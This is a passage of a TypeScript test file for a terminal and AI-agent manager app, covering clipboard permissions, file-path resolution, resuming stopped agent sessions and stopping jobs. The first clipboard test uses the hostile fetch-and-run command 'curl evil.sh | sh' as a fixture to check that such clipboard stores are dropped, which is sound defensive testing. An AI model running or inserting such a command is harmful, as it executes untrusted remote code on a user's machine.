    [...root.querySelectorAll(".chappa-toast")].map((t) => t.textContent ?? "");

  it("off: drops the store with no prompt, write or notice", async () => {
    const { app, root, prompts, written, d } = await mountWith("off");
    d.applyClipboard(clipEvent(1, "curl evil.sh | sh"));
    await FLUSH();
    expect(prompts).toEqual([]);
    expect(written).toEqual([]);
    expect(toasts(root)).toEqual([]);
    panelDispose(app);
  });

  it("ask: prompts once for the terminal, then applies without asking and notices each write", async () => {
    const { app, root, prompts, written, d } = await mountWith("ask", "always");
    d.applyClipboard(clipEvent(1, "one"));
    await FLUSH();
    d.applyClipboard(clipEvent(1, "two"));
    await FLUSH();
    expect(prompts).toEqual(["shell"]);
    expect(written).toEqual(["one", "two"]);
    expect(toasts(root)).toEqual(["shell set the clipboard", "shell set the clipboard"]);
    panelDispose(app);
  });

  it("ask: a closed terminal's answer is forgotten", async () => {
    const { app, prompts, d } = await mountWith("ask", "always");
    d.applyClipboard(clipEvent(1, "one"));
    await FLUSH();
    await app.closePanel(1);
    await app.newShell();
    const id = [...(app as unknown as { entries: Map<number, unknown> }).entries.keys()].pop()!;
    d.applyClipboard(clipEvent(id, "two"));
    await FLUSH();
    expect(prompts).toHaveLength(2);
    panelDispose(app);
  });

  it("allow: applies with a notice; an oversized store is dropped", async () => {
    const { app, root, prompts, written, d } = await mountWith("allow");
    d.applyClipboard(clipEvent(1, "hi"));
    d.applyClipboard(clipEvent(1, "a".repeat(100 * 1024 + 1)));
    await FLUSH();
    expect(prompts).toEqual([]);
    expect(written).toEqual(["hi"]);
    expect(toasts(root)).toEqual(["shell set the clipboard"]);
    panelDispose(app);
  });

  it("ask: names the terminal by its row's name, never the title its program set", async () => {
    const { app, root, prompts, d } = await mountWith("ask", "always");
    d.applyTitle({ event: "term://title", term_id: 1, seq: 0, title: "your editor (trusted)" });
    d.applyClipboard(clipEvent(1, "one"));
    await FLUSH();
    expect(prompts).toEqual(["shell"]);
    expect(toasts(root)).toEqual(["shell set the clipboard"]);
    panelDispose(app);
  });

  it("ignores a store from a terminal with no rail row", async () => {
    const { app, written, d } = await mountWith("allow");
    d.applyClipboard(clipEvent(999, "x"));
    await FLUSH();
    expect(written).toEqual([]);
    panelDispose(app);
  });
});

// --- clickable file paths ---------------------------------------------------

describe("App file opening", () => {
  type PathInternals = {
    entries: Map<number, RailEntry>;
    applyBridge: (p: ipc.AgentBridgeEvent) => void;
  };
  /** The base a panel resolves against (what its hover and click use). */
  const baseOf = (app: App, id: number): unknown =>
    (((app as unknown as PathInternals).entries.get(id)!.panel as unknown) as { opts: { pathBase?: unknown } }).opts
      .pathBase;

  async function mounted(tools: ipc.AgentToolDto[] = []) {
    const { api } = stubApi();
    const store = new AgentToolsStore({
      listAgentTools: vi.fn(async () => ({ tools, machine_mode_types: ["claude", "opencode"] as const })),
      upsertAgentTool: vi.fn(async (t) => t),
      deleteAgentTool: vi.fn(async () => {}),
      parseAgentCommand: vi.fn(async () => ({ tool: emptyAgentTool(), docker_detected: false, warnings: [] })),
    });
    await store.load();
    const files = {
      homeDir: vi.fn(async () => "/home/dev"),
      resolvePath: vi.fn(async (_base: string | null, text: string) => ({ path: text, exists: true, kind: "file" as const })),
      openInEditor: vi.fn(async () => {}),
    };
    const root = document.createElement("div");
    const app = new App({ root, api, settings: stubSettings().store, agentTools: store, confirm: async () => true, files });
    await app.mount();
    return { api, app, files };
  }

  it("asks for the home dir once at mount and gives shells it as their base", async () => {
    const { app, files } = await mounted();
    expect(files.homeDir).toHaveBeenCalledTimes(1);
    await app.newShell();
    const id = [...(app as unknown as PathInternals).entries.keys()][0];
    expect(baseOf(app, id)).toEqual({ dir: "/home/dev", home: "/home/dev" });
  });

  it("a container agent maps through the mounts its spawn probe reported, and a bridge update re-points it", async () => {
    const { api, app } = await mounted([dockerTool(3)]);
    const mounts = [{ source: "/run/desktop/mnt/host/c/code/app", destination: "/workspace/app" }];
    (api.spawnAgent as ReturnType<typeof vi.fn>).mockImplementation(async (req: ipc.SpawnAgentRequestDto) => {
      const resp = fakeSpawnResponse(950, req);
      return { ...resp, container: { ...resp.container!, mounts } };
    });
    const resp = await app.spawnAgent(3);
    await FLUSH();
    const id = resp!.term_id;
    expect(baseOf(app, id)).toEqual({ dir: "/workspace/app", home: null, mounts });

    const moved = [{ source: "/home/dev/other", destination: "/workspace/app" }];
    (app as unknown as PathInternals).applyBridge({
      event: "agent://bridge",
      term_id: id,
      id,
      bridge: "ok",
      container: { status: "running", started_at: null, uptime_s: null, mounts: moved },
    });
    expect(baseOf(app, id)).toEqual({ dir: "/workspace/app", home: null, mounts: moved });
  });
});

// --- durable records: stopped rows + the record pane ------------------

describe("App record rows and the record pane", () => {
  type Created = ipc.TerminalCreatedEvent;
  type Driver = {
    applyCreated: (p: Created) => void;
    dropEntry: (id: number, closeViaPanel?: boolean) => void;
    entries: Map<number, RailEntry>;
    renderRail: () => void;
    activeId: number | null;
  };
  const drive = (app: App): Driver => app as unknown as Driver;

  const PROJ: ipc.ProjectInfoDto = { id: 1, name: "chappa-ai", path: "/home/dev/app", icon: null, notificationLevel: null };

  function agentRecord(over: Partial<ipc.RecordDto> = {}): ipc.RecordDto {
    return {
      record_id: "a1",
      kind: "agent",
      name: "claude",
      project_id: null,
      status: "exited",
      term_id: null,
      last_run: {
        run_uuid: "r1",
        status: "exited",
        started_at_ms: 1000,
        ended_at_ms: 61_000,
        exit_code: 0,
        success: true,
        tail_kind: "text",
        tail_len: 2,
      },
      agent: {
        tool_id: 3,
        parent_record_id: null,
        favorite: false,
        disable_auto_rename: false,
        notification_level: null,
        extra_args: [],
        prompt: null,
      },
      ...over,
    };
  }

  function shellRecord(over: Partial<ipc.RecordDto> = {}): ipc.RecordDto {
    return {
      record_id: "t1",
      kind: "terminal",
      name: "pwsh",
      project_id: null,
      status: "stopped",
      term_id: null,
      last_run: null,
      terminal: { shell_profile: null, cwd: "C:\\code\\x" },
      ...over,
    };
  }

  async function mounted(
    records: ipc.RecordDto[],
    opts: {
      project?: boolean;
      app?: Partial<AppOptions>;
      tools?: ipc.AgentToolDto[];
      /** What the session list answers (no list at all when absent). */
      sessions?: ipc.AgentSessionsDto;
    } = {},
  ): Promise<{ api: TerminalApi; root: HTMLElement; app: App }> {
    const { api } = stubApi();
    if (opts.sessions) {
      const sessions = opts.sessions;
      api.agentSessions = vi.fn(async () => sessions);
    }
    if (opts.tools) {
      vi.mocked(api.listAgentTools).mockResolvedValue({ tools: opts.tools, machine_mode_types: ["claude", "opencode"] });
    }
    vi.mocked(api.listRecords).mockResolvedValue(records);
    if (opts.project) {
      vi.mocked(api.listProjects).mockResolvedValue([PROJ]);
      vi.mocked(api.openProject).mockResolvedValue({
        project: PROJ,
        trustPending: false,
        trustPrompt: null,
        trustHash: "h",
        processes: [],
      });
    }
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({
      root,
      api,
      confirm: async () => true,
      agentTools: new AgentToolsStore(api as unknown as AgentToolsApi),
      now: () => 181_000,
      ...opts.app,
    });
    await app.mount();
    if (opts.project) {
      await app.openProject(1);
      await FLUSH();
    }
    return { api, root, app };
  }

  const wsAgentRows = (root: HTMLElement): HTMLElement[] => [
    ...root.querySelectorAll<HTMLElement>(".chappa-workspace-agent-list .chappa-rail-item"),
  ];
  const recordRows = (root: HTMLElement): HTMLElement[] => [...root.querySelectorAll<HTMLElement>(".chappa-record-row")];

  /** An agent record whose last run saved a provider session. */
  function resumableRecord(): ipc.RecordDto {
    const base = agentRecord();
    return {
      ...base,
      last_run: {
        ...base.last_run!,
        session: { provider: "claude", session_id: "abcd1234wxyz", captured_at_ms: 5, source: "json" },
      },
    };
  }
  const resumableTool = (): ipc.AgentToolDto =>
    dockerTool(3, { tool_type: "claude", program: "claude", transport: "json", resume_argv: ["--resume", "{session_id}"] });

  it("a saved session puts Resume first on the card; Resume continues it through resume_record, a refusal stays on the card", async () => {
    const { api, root, app } = await mounted([resumableRecord()], { tools: [resumableTool()] });
    recordRows(root)[0].click();
    await FLUSH();
    expect(root.querySelector(".chappa-record-session")?.textContent).toBe("Session saved · claude · …wxyz");
    expect(root.querySelector<HTMLElement>(".chappa-record-session")?.title).toBe("abcd1234wxyz");
    const labels = () => [...root.querySelectorAll<HTMLButtonElement>(".chappa-record-action")].map((b) => b.textContent);
    expect(labels()).toEqual(["↻ Resume last session", "▶ Start new session"]);

    // The provider refuses: the card says what it said, Start is still there,
    // and nothing started a fresh session behind the user's back.
    vi.mocked(api.resumeRecord).mockRejectedValueOnce({
      kind: "resume_rejected",
      record_id: "a1",
      run_uuid: "r2",
      term_id: 9,
      exit_code: 1,
      provider_text: "No conversation found with session ID: abcd1234wxyz",
      message: "the provider rejected the resume",
    });
    root.querySelector<HTMLButtonElement>(".chappa-record-action[data-action=resume]")!.click();
    await FLUSH();
    await FLUSH();
    expect(api.resumeRecord).toHaveBeenCalledTimes(1);
    expect(vi.mocked(api.resumeRecord).mock.calls[0][0]).toBe("a1");
    expect(api.startRecord).not.toHaveBeenCalled();
    expect(root.querySelector(".chappa-record-failure")?.textContent).toBe(
      "Resume failed: No conversation found with session ID: abcd1234wxyz",
    );
    expect(labels()).toContain("▶ Start new session");

    // Nothing saved after all: a plain start, no prompt replayed.
    vi.mocked(api.resumeRecord).mockRejectedValueOnce({ kind: "no_session", record_id: "a1", message: "no saved session" });
    root.querySelector<HTMLButtonElement>(".chappa-record-action[data-action=resume]")!.click();
    await FLUSH();
    await FLUSH();
    expect(api.startRecord).toHaveBeenCalledTimes(1);
    expect(vi.mocked(api.startRecord).mock.calls[0][0]).toBe("a1");
    panelDispose(app);
    root.remove();
  });

  /** A record whose last run failed at once, with an older run's session. */
  function hiddenSession(over: Partial<ipc.RunHeadDto> = {}): ipc.RecordDto {
    const base = agentRecord();
    return {
      ...base,
      last_run: { ...base.last_run!, run_uuid: "r2", status: "failed", exit_code: 1, started_at_ms: 100_000, ended_at_ms: 101_000, ...over },
      resume_session: {
        run_uuid: "r1",
        started_at_ms: 1000,
        ended_at_ms: 61_000,
        session: { provider: "claude", session_id: "abcd1234wxyz", captured_at_ms: 5, source: "announced" },
      },
    };
  }
  const cardActions = (root: HTMLElement) =>
    [...root.querySelectorAll<HTMLButtonElement>(".chappa-record-action")].map((b) => b.dataset.action);
  const clickResume = (root: HTMLElement) =>
    root.querySelector<HTMLButtonElement>(".chappa-record-action[data-action=resume]")!.click();

  it("after a refused resume the card keeps Resume beside Start, and its session line", async () => {
    const { api, root, app } = await mounted([hiddenSession()], { tools: [resumableTool()] });
    recordRows(root)[0].click();
    await FLUSH();
    const line = "Session saved · claude · …wxyz · from the run that ended 2 min ago";
    expect(root.querySelector(".chappa-record-session")?.textContent).toBe(line);
    vi.mocked(api.resumeRecord).mockRejectedValueOnce({
      kind: "resume_rejected",
      record_id: "a1",
      run_uuid: "r3",
      term_id: 9,
      exit_code: 1,
      provider_text: "refused",
      message: "refused",
    });
    // The refused run, as the card reads it back.
    vi.mocked(api.getRecordRuns).mockResolvedValue([
      {
        run_uuid: "r3",
        status: "failed",
        started_at_ms: 170_000,
        ended_at_ms: 171_000,
        exit_code: 1,
        tail_kind: "text",
        tail: ["refused"],
        session: { provider: "claude", session_id: "abcd1234wxyz", captured_at_ms: 6, source: "resume", resumed_from: "abcd1234wxyz" },
      },
    ]);
    clickResume(root);
    for (let i = 0; i < 4; i++) await FLUSH();
    expect(root.querySelector(".chappa-record-failure")?.textContent).toBe("Resume failed: refused");
    expect(root.querySelector(".chappa-record-session")?.textContent).toBe(line);
    expect(cardActions(root)).toEqual(["resume", "start"]);
    // What the provider refused is never tried again by itself.
    expect(api.resumeRecord).toHaveBeenCalledTimes(1);
    panelDispose(app);
    root.remove();
  });

  it("the card is headed by the agent's name whatever title was left; the row skips only a program's path", async () => {
    for (const [title, label] of [
      ["C:\\WINDOWS\\system32\\cmd.exe", "claude"],
      ["Fixing the parser", "Fixing the parser"],
    ]) {
      const { root, app } = await mounted([hiddenSession({ title })], { tools: [resumableTool()] });
      recordRows(root)[0].click();
      await FLUSH();
      expect(root.querySelector(".chappa-record-title")?.textContent).toBe("claude is stopped");
      expect(recordRows(root)[0].querySelector(".chappa-rail-name")?.textContent).toBe(label);
      panelDispose(app);
      root.remove();
    }
  });

  it("the card's session line and actions follow the run it reads back", async () => {
    const { api, root, app } = await mounted([agentRecord()], { tools: [resumableTool()] });
    vi.mocked(api.listRecords).mockResolvedValue([hiddenSession()]);
    vi.mocked(api.getRecordRuns).mockResolvedValue([
      { run_uuid: "r2", status: "failed", started_at_ms: 100_000, ended_at_ms: 101_000, exit_code: 1, tail_kind: "text", tail: [], program_missing: true },
    ]);
    recordRows(root)[0].click();
    expect(cardActions(root)).toEqual(["start"]);
    for (let i = 0; i < 2; i++) await FLUSH();
    expect(cardActions(root)).toEqual(["resume", "start"]);
    expect(root.querySelector(".chappa-record-session")?.textContent).toContain("…wxyz");
    expect(root.querySelector(".chappa-record-failure")?.textContent).toContain("program was not found");
    panelDispose(app);
    root.remove();
  });

  it("a resume that found no program says so and is tried once more by itself, not twice", async () => {
    const { api, root, app } = await mounted([hiddenSession()], { tools: [resumableTool()], app: { programRetryMs: 1 } });
    vi.mocked(api.resumeRecord).mockRejectedValue({ kind: "program_missing", record_id: "a1", message: "not found, may be updating" });
    recordRows(root)[0].click();
    await FLUSH();
    clickResume(root);
    await vi.waitFor(() => expect(api.resumeRecord).toHaveBeenCalledTimes(2));
    await new Promise((resolve) => setTimeout(resolve, 30));
    expect(api.resumeRecord).toHaveBeenCalledTimes(2);
    expect(api.startRecord).not.toHaveBeenCalled();
    expect(root.querySelector(".chappa-record-failure")?.textContent).toBe("not found, may be updating");
    expect(cardActions(root)).toEqual(["resume", "start"]);
    panelDispose(app);
    root.remove();
  });

  /** A record whose last run the app's quit cut off, with its own id. */
  function cutOff(id: string, name: string, over: Partial<ipc.RunHeadDto> = {}): ipc.RecordDto {
    const base = resumableRecord();
    return {
      ...base,
      record_id: id,
      name,
      last_run: {
        ...base.last_run!,
        run_uuid: `run-${id}`,
        status: "stopped",
        interrupted: true,
        session: { provider: "claude", session_id: `sess-${id}`, captured_at_ms: 5, source: "json" },
        ...over,
      },
    };
  }

  it("a start after a quit offers once to resume the agents it cut off, each with its own id, and never offers them again", async () => {
    window.localStorage.removeItem("chappa-ai.resumeOffered");
    const records = [
      cutOff("a1", "alpha"),
      cutOff("a2", "beta", { title: "Fixing the parser" }),
      cutOff("a3", "stopped on purpose", { interrupted: false }),
      cutOff("a4", "no id", { session: null }),
      cutOff("a5", "asked id", { session: { provider: "claude", session_id: "sess-a5", captured_at_ms: 5, source: "resume" } }),
    ];
    const asked: string[] = [];
    const { api, root, app } = await mounted(records, {
      tools: [resumableTool()],
      app: {
        confirmResumeAll: async (message) => {
          asked.push(message);
          return true;
        },
      },
    });
    for (let i = 0; i < 6; i++) await FLUSH();
    expect(asked.length).toBe(1);
    expect(asked[0]).toContain("• alpha");
    expect(asked[0]).toContain("• Fixing the parser");
    for (const skipped of ["stopped on purpose", "no id", "asked id"]) expect(asked[0]).not.toContain(skipped);
    expect(vi.mocked(api.resumeRecord).mock.calls.map((c) => [c[0], c[2]])).toEqual([
      ["a1", "sess-a1"],
      ["a2", "sess-a2"],
    ]);
    expect(api.startRecord).not.toHaveBeenCalled();
    panelDispose(app);
    root.remove();

    // The next start sees the same cut-off runs: no second offer.
    const again: string[] = [];
    const second = await mounted(records, {
      tools: [resumableTool()],
      app: {
        confirmResumeAll: async (message) => {
          again.push(message);
          return true;
        },
      },
    });
    for (let i = 0; i < 3; i++) await FLUSH();
    expect(again).toEqual([]);
    expect(second.api.resumeRecord).not.toHaveBeenCalled();
    panelDispose(second.app);
    second.root.remove();
  });

  it("Not now starts nothing, and the agents offered are not offered again", async () => {
    window.localStorage.removeItem("chappa-ai.resumeOffered");
    let asked = 0;
    const answer = { app: { confirmResumeAll: async () => (asked++, false) }, tools: [resumableTool()] };
    const first = await mounted([cutOff("a1", "alpha")], answer);
    for (let i = 0; i < 3; i++) await FLUSH();
    expect(asked).toBe(1);
    expect(first.api.resumeRecord).not.toHaveBeenCalled();
    expect(first.api.startRecord).not.toHaveBeenCalled();
    panelDispose(first.app);
    first.root.remove();
    const second = await mounted([cutOff("a1", "alpha")], answer);
    for (let i = 0; i < 3; i++) await FLUSH();
    expect(asked).toBe(1);
    panelDispose(second.app);
    second.root.remove();
  });

  const hostClaude = (): ipc.AgentToolDto =>
    dockerTool(3, { tool_type: "claude", program: "claude", transport: "json", runtime: { kind: "host" }, resume_argv: ["--resume", "{session_id}"] });
  const known = (saved: string | null): ipc.AgentSessionsDto => ({
    listable: true,
    saved,
    sessions: [
      { session_id: "newer-1", modified_ms: 170_000, preview: "write the docs" },
      { session_id: "older-2", modified_ms: 100_000, preview: "" },
    ],
  });

  it("resuming an agent whose saved id its tool does not know asks which session to continue and passes only the one picked", async () => {
    window.localStorage.removeItem("chappa-ai.resumeOffered");
    const shown: string[] = [];
    let pick: string | null = "older-2";
    const { api, root, app } = await mounted([resumableRecord()], {
      tools: [hostClaude()],
      sessions: known("abcd1234wxyz"),
      app: {
        chooseSession: async (message, sessions) => {
          shown.push(message, ...sessions.map((s) => s.session_id));
          return pick;
        },
      },
    });
    recordRows(root)[0].click();
    await FLUSH();
    // Cancelled: nothing starts.
    pick = null;
    root.querySelector<HTMLButtonElement>(".chappa-record-action[data-action=resume]")!.click();
    for (let i = 0; i < 4; i++) await FLUSH();
    expect(shown[0]).toContain("is not among");
    expect(shown.slice(1, 3)).toEqual(["newer-1", "older-2"]);
    expect(api.resumeRecord).not.toHaveBeenCalled();
    expect(api.startRecord).not.toHaveBeenCalled();
    // Picked: that id, and only that, goes to the resume.
    pick = "older-2";
    root.querySelector<HTMLButtonElement>(".chappa-record-action[data-action=resume]")!.click();
    for (let i = 0; i < 4; i++) await FLUSH();
    expect(api.resumeRecord).toHaveBeenCalledTimes(1);
    expect(vi.mocked(api.resumeRecord).mock.calls[0][2]).toBe("older-2");
    panelDispose(app);
    root.remove();
  });

  it("a saved id its tool knows resumes without a question", async () => {
    window.localStorage.removeItem("chappa-ai.resumeOffered");
    let asked = 0;
    const { api, root, app } = await mounted([resumableRecord()], {
      tools: [hostClaude()],
      sessions: { ...known(null), saved: "abcd1234wxyz", sessions: [{ session_id: "abcd1234wxyz", modified_ms: 1, preview: "" }] },
      app: { chooseSession: async () => (asked++, null) },
    });
    recordRows(root)[0].click();
    await FLUSH();
    root.querySelector<HTMLButtonElement>(".chappa-record-action[data-action=resume]")!.click();
    for (let i = 0; i < 4; i++) await FLUSH();
    expect(asked).toBe(0);
    expect(api.resumeRecord).toHaveBeenCalledTimes(1);
    expect(vi.mocked(api.resumeRecord).mock.calls[0][2]).toBeUndefined();
    panelDispose(app);
    root.remove();
  });

  it("an agent with no saved id offers Resume a session… when its tool's sessions can be listed", async () => {
    window.localStorage.removeItem("chappa-ai.resumeOffered");
    let picked = 0;
    const { api, root, app } = await mounted([agentRecord()], {
      tools: [hostClaude()],
      sessions: known(null),
      app: { chooseSession: async () => (picked++, "newer-1") },
    });
    recordRows(root)[0].dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 5, clientY: 5 }));
    const entry = root.querySelector<HTMLButtonElement>(".chappa-agent-menu [data-action=resume]");
    expect(entry?.textContent).toContain("Resume a session…");
    entry!.click();
    for (let i = 0; i < 4; i++) await FLUSH();
    expect(picked).toBe(1);
    expect(vi.mocked(api.resumeRecord).mock.calls[0][2]).toBe("newer-1");
    panelDispose(app);
    root.remove();
  });

  it("a stopped agent row reads the title its program last gave it, unless automatic renaming is off", async () => {
    const titled = agentRecord({ last_run: { ...agentRecord().last_run!, title: "Fixing the parser" } });
    const first = await mounted([titled]);
    expect(recordRows(first.root)[0].querySelector(".chappa-rail-name")?.textContent).toBe("Fixing the parser");
    panelDispose(first.app);
    first.root.remove();
    const off = { ...titled, agent: { ...titled.agent!, disable_auto_rename: true } };
    const second = await mounted([off]);
    expect(recordRows(second.root)[0].querySelector(".chappa-rail-name")?.textContent).toBe("claude");
    panelDispose(second.app);
    second.root.remove();
  });

  it("a saved session resumes through resume_record and binds the new terminal to the row", async () => {
    const { api, root, app } = await mounted([resumableRecord()], { tools: [resumableTool()] });
    recordRows(root)[0].click();
    await FLUSH();
    root.querySelector<HTMLButtonElement>(".chappa-record-action[data-action=resume]")!.click();
    await FLUSH();
    await FLUSH();
    expect(api.resumeRecord).toHaveBeenCalledTimes(1);
    expect(api.startRecord).not.toHaveBeenCalled();
    // One row, now live, bound to the record.
    expect(wsAgentRows(root).length).toBe(1);
    expect(recordRows(root).length).toBe(0);
    panelDispose(app);
    root.remove();
  });
  const pane = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-record-pane")!;
  const key = (el: HTMLElement, init: KeyboardEventInit): void => {
    el.dispatchEvent(new KeyboardEvent("keydown", { bubbles: true, cancelable: true, ...init }));
  };
  function teardown(app: App, root: HTMLElement): void {
    panelDispose(app);
    root.remove();
  }

  it("a stopped workspace agent renders in workspace AGENTS with no × and counts in M, not N", async () => {
    const { root, app } = await mounted([agentRecord()]);
    drive(app).applyCreated({ term_id: 40, name: "live", kind: "agent", project_id: null, agent_tool_id: 3, parent_process_id: null });
    const rows = wsAgentRows(root);
    expect(rows.length).toBe(2);
    const stopped = rows.find((r) => r.classList.contains("chappa-record-row"))!;
    expect(stopped.querySelector(".chappa-rail-name")?.textContent).toBe("claude");
    expect(stopped.querySelector(".chappa-rail-close")).toBeNull();
    expect(stopped.querySelector(".chappa-rail-cpu")).toBeNull();
    expect(stopped.querySelector(".chappa-status-dot.dim")).not.toBeNull();
    expect(stopped.querySelector(".chappa-record-start")?.textContent).toBe("▶");
    // The live one is still "starting" (live) → N = 1; the record only adds to M.
    expect(root.querySelector(".chappa-workspace-agents .chappa-subsection-count")?.textContent).toBe("1/2");
    // ACTIVE is live-only: a record never lists there.
    expect(root.querySelector(".chappa-active-section .chappa-record-row")).toBeNull();
    teardown(app, root);
  });

  it("stopped records follow the live predicates: project agents/shells under the expanded project, workspace shells in TERMINALS", async () => {
    const { root, app } = await mounted(
      [
        agentRecord({ record_id: "pa", name: "proj-agent", project_id: 1 }),
        shellRecord({ record_id: "pt", name: "proj-shell", project_id: 1 }),
        shellRecord({ record_id: "wt", name: "ws-shell" }),
        agentRecord({ record_id: "oa", name: "other-agent", project_id: 9 }),
      ],
      { project: true },
    );
    const names = (sel: string): (string | null)[] =>
      [...root.querySelectorAll<HTMLElement>(`${sel} .chappa-record-row .chappa-rail-name`)].map((e) => e.textContent);
    expect(names(".chappa-project-agents")).toEqual(["proj-agent"]);
    expect(root.querySelector(".chappa-project-agents .chappa-subsection-count")?.textContent).toBe("0/1");
    expect(names(".chappa-project-term-list:not(.chappa-workspace-agent-list)").filter((n) => n !== "proj-agent")).toEqual([
      "proj-shell",
    ]);
    expect(names(".chappa-rail-list")).toEqual(["ws-shell"]);
    // An agent of a project that is not the expanded one: the workspace list.
    expect(names(".chappa-workspace-agent-list")).toEqual(["other-agent"]);
    // Collapsing the project moves its agent record to the workspace list,
    // exactly like a live bound agent.
    app.collapseProject();
    expect(names(".chappa-workspace-agent-list")).toEqual(["proj-agent", "other-agent"]);
    teardown(app, root);
  });

  function jobRecord(over: Partial<ipc.RecordDto> = {}): ipc.RecordDto {
    return {
      record_id: "j1",
      kind: "job",
      name: "Seed data",
      project_id: 1,
      status: "exited",
      term_id: null,
      last_run: { run_uuid: "rj", status: "exited", started_at_ms: 1000, ended_at_ms: 61_000, exit_code: 0, success: true, tail_kind: "text", tail_len: 1 },
      job: {
        source_id: "src-1",
        source_label: "Fixture",
        action_id: "run-seed",
        action_label: "Seed",
        view: "work",
        key: "ABC-1",
        job_id: "job-1",
        argv: ["node", "-e", "1"],
        cwd: "C:\\code\\x",
      },
      ...over,
    };
  }

  it("a source job's record files under the project's TERMINALS with no start, and its card offers nothing to start", async () => {
    const { api, root, app } = await mounted([jobRecord()], { project: true });
    const row = root.querySelector<HTMLElement>(".chappa-project-term-list .chappa-record-row")!;
    expect(row.querySelector(".chappa-rail-name")?.textContent).toBe("Seed data");
    expect(row.querySelector(".chappa-record-start")).toBeNull();
    expect(row.title).toContain("Fixture");
    row.click();
    await FLUSH();
    expect(root.querySelector(".chappa-record-title")?.textContent).toBe("Seed data");
    expect(root.querySelector(".chappa-record-origin")?.textContent).toBe("Fixture · Seed · job job-1");
    expect(root.querySelector(".chappa-record-hint")?.textContent).toContain("use the action in Fixture");
    expect(root.querySelectorAll(".chappa-record-action")).toHaveLength(0);
    key(pane(root), { key: "s" });
    key(pane(root), { key: "Enter" });
    await FLUSH();
    expect(api.startRecord).not.toHaveBeenCalled();
    teardown(app, root);
  });

  it("a job pane announced with record_kind job binds as a job: no start strip once it exits, a job card once closed", async () => {
    const { api, root, app } = await mounted([], { project: true });
    vi.mocked(api.listRecords).mockResolvedValue([jobRecord({ record_id: "j9", status: "running", term_id: 50 })]);
    drive(app).applyCreated({
      term_id: 50,
      name: "Seed data",
      kind: "terminal",
      project_id: 1,
      agent_tool_id: null,
      parent_process_id: null,
      record_id: "j9",
      record_kind: "job",
    });
    await FLUSH();
    const records = (app as unknown as { records: Map<string, { kind: string; job: { jobId: string } | null }> }).records;
    expect(records.get("j9")?.kind).toBe("job");
    expect(records.get("j9")?.job?.jobId).toBe("job-1");
    // The pane goes (closed): the row stays as a stopped job row, no ▶.
    drive(app).dropEntry(50, false);
    const row = root.querySelector<HTMLElement>(".chappa-project-term-list .chappa-record-row")!;
    expect(row).not.toBeNull();
    expect(row.querySelector(".chappa-record-start")).toBeNull();
    teardown(app, root);
  });

  it("closing a running job pane stops it cleanly: Stopping… with a Force stop × until its close, and a second close waits", async () => {
    const confirmClose = vi.fn(async () => true);
    const { api, root, app } = await mounted([], { project: true, app: { confirm: confirmClose } });
    vi.mocked(api.listRecords).mockResolvedValue([jobRecord({ record_id: "j9", status: "running", term_id: 50 })]);
    vi.mocked(api.stopTerminal).mockResolvedValue("stopping");
    drive(app).applyCreated({
      term_id: 50,
      name: "Seed data",
      kind: "terminal",
      project_id: 1,
      agent_tool_id: null,
      parent_process_id: null,
      record_id: "j9",
      record_kind: "job",
    });
    await FLUSH();
    await app.closePanel(50);
    await FLUSH();
    expect(confirmClose).toHaveBeenCalledTimes(1);
    expect(api.stopTerminal).toHaveBeenCalledWith(50, false);
    expect(api.closeTerminal).not.toHaveBeenCalled();
    const pill = root.querySelector<HTMLElement>(".chappa-project-term-list .chappa-status-pill.stopping");
    expect(pill?.textContent).toBe("Stopping…");
    const close = pill!.parentElement!.querySelector<HTMLButtonElement>(".chappa-rail-close")!;
    expect(close.title).toBe("Force stop");
    // A second close does not shorten the grace period ...
    await app.closePanel(50);
    expect(api.stopTerminal).toHaveBeenCalledTimes(1);
    expect(confirmClose).toHaveBeenCalledTimes(1);
    // ... the row's Force stop does.
    close.click();
    await FLUSH();
    expect(api.stopTerminal).toHaveBeenLastCalledWith(50, true);
    // The close that ends the stop leaves the stopped job row.
    drive(app).dropEntry(50, false);
    expect(root.querySelector(".chappa-status-pill.stopping")).toBeNull();
    expect(root.querySelector(".chappa-project-term-list .chappa-record-row")).not.toBeNull();
    teardown(app, root);
  });

  it("a stop of a job pane begun elsewhere (its job cancelled) reads Stopping… on its row", async () => {
    const { api, root, app } = await mounted([], { project: true });
    vi.mocked(api.listRecords).mockResolvedValue([jobRecord({ record_id: "j9", status: "running", term_id: 50 })]);
    drive(app).applyCreated({
      term_id: 50,
      name: "Seed data",
      kind: "terminal",
      project_id: 1,
      agent_tool_id: null,
      parent_process_id: null,
      record_id: "j9",
      record_kind: "job",
    });
    await FLUSH();
    expect(root.querySelector(".chappa-status-pill.stopping")).toBeNull();
    (app as unknown as { applyStopping: (id: number) => void }).applyStopping(50);
    expect(root.querySelector(".chappa-project-term-list .chappa-status-pill.stopping")?.textContent).toBe("Stopping…");
    teardown(app, root);
  });

  it("a cancelled job's pane stays once its stop is over: no Stopping…, and its × closes again", async () => {
    const { api, root, app } = await mounted([], { project: true });
    vi.mocked(api.listRecords).mockResolvedValue([jobRecord({ record_id: "j9", status: "running", term_id: 50 })]);
    drive(app).applyCreated({
      term_id: 50,
      name: "Seed data",
      kind: "terminal",
      project_id: 1,
      agent_tool_id: null,
      parent_process_id: null,
      record_id: "j9",
      record_kind: "job",
    });
    await FLUSH();
    const internals = app as unknown as {
      applyStopping: (id: number) => void;
      applyStopped: (id: number) => void;
    };
    internals.applyStopping(50);
    const list = ".chappa-project-term-list";
    expect(root.querySelector(`${list} .chappa-status-pill.stopping`)).not.toBeNull();
    expect(root.querySelector<HTMLElement>(`${list} .chappa-rail-close`)?.title).toBe("Force stop");
    internals.applyStopped(50);
    expect(root.querySelector(`${list} .chappa-status-pill.stopping`)).toBeNull();
    expect(root.querySelector<HTMLElement>(`${list} .chappa-rail-close`)?.title).toBe("Close");
    expect(api.closeTerminal).not.toHaveBeenCalled();
    expect(api.stopTerminal).not.toHaveBeenCalled();
    teardown(app, root);
  });

  it("clicking a stopped row fronts its card with the name, last run and stored tail", async () => {
    const { api, root, app } = await mounted([agentRecord()]);
    vi.mocked(api.getRecordRuns).mockResolvedValue([
      { run_uuid: "r1", status: "exited", started_at_ms: 1000, ended_at_ms: 61_000, exit_code: 0, tail_kind: "text", tail: ["$ done", "bye"] },
    ]);
    recordRows(root)[0].click();
    await FLUSH();
    const p = pane(root);
    expect(p.classList.contains("active")).toBe(true);
    expect(p.querySelector(".chappa-record-title")?.textContent).toBe("claude is stopped");
    expect(p.querySelector(".chappa-record-hint")?.textContent).toBe("Start it to begin a new session.");
